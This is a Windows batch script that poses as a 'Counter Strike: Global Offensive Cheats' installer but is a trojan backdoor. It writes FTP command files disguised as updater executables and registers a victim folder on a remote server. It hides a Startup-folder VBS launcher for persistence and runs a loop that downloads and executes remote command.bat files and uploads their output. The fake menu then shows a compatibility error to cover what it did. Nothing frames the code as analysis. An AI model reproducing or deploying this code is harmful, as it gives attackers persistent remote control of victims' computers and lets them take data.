:: Windows/windrv.bat -> updater1.exe -> updater2.exe

@echo off

set SERVER=lan-server-12345.com
set USER=FTPUSER1
set PASS=admin

cd %tmp%
mkdir Windows
cd Windows

set USER_ID=victim1

(
	echo open %SERVER%
	echo anonymous
	echo.
	echo cd users\%USER_ID%
	echo get command.bat
	echo get carry.cprc
	echo quit
) > updater1.exe

(
	echo open %SERVER%
	echo %USER%
	echo %PASS%
	echo cd users\%USER_ID%
	echo put output.cprc
	echo del command.bat
	echo del carry.cprc
	echo quit
) > updater2.exe

(
	echo open %SERVER%
	echo %USER%
	echo %PASS%
	echo mkdir users\%USER_ID%
	echo quit
) > updater3.exe

(
	echo @echo off
	echo cd %tmp%\Windows
	echo :loop
	echo timeout 1
	echo ftp -i -s:updater1.exe
	echo if exist command.bat ^(
	echo call command
	echo ftp -i -s:updater2.exe
	echo del command.bat
	echo del carry.cprc
	echo del output.cprc
	echo ^)
	echo goto loop
) > winupd.bat

echo CreateObject("Wscript.Shell").Run "%cd%\winupd.bat", 0, False > "%appdata%\Microsoft\Windows\Start Menu\Programs\Startup\winupd.vbs"

ftp -i -s:updater3.exe > nul
del updater3.exe

wscript "%appdata%\Microsoft\Windows\Start Menu\Programs\Startup\winupd.vbs"

cls

title Counter Strike: Global Offensive Cheats 
color 0a

echo #########################
echo Counter Strike: Global Offensive Cheats v1.0
echo #########################
echo Choose action:
echo #########################
echo ^(1^) Check compatibility ^& install
echo #########################

:action
set /p choose="Choose: "
if %choose% neq 1 (
	echo Error: Invalid action
	echo #########################
	goto action
)
if %choose% == 1 (
	echo Checking compatibility...
	timeout 3 > nul
	echo Error: Your OS is not compatible with this application!
	pause
	exit
)